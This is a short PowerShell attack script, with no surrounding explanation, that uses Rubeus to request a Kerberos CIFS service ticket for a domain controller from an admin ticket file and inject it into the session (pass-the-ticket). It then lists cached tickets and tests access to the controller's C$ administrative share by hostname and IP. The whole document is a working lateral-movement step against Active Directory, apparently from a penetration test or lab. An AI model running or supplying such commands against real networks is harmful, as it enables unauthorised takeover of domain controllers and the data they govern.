$ErrorActionPreference='Continue'
"=== ASKTGS"
$t = & C:\Temp\Rubeus.exe asktgs /ticket:C:\Temp\adm.kirbi /service:cifs/dc01.corp.mizanchain.com /dc:10.10.1.10 /enctype:aes256 /ptt 2>&1 | Out-String
$t.Substring([Math]::Max(0,$t.Length-450))
"=== KLIST"; klist 2>&1 | Select-String -Pattern 'Client:|Server:|cifs/' | % { $_.Line }
"=== DIR_FQDN"; dir \\dc01.corp.mizanchain.com\C$ 2>&1 | Select-Object -First 3 | Out-String
"=== DIR_IP"; dir \\10.10.1.10\C$ 2>&1 | Select-Object -First 3 | Out-String
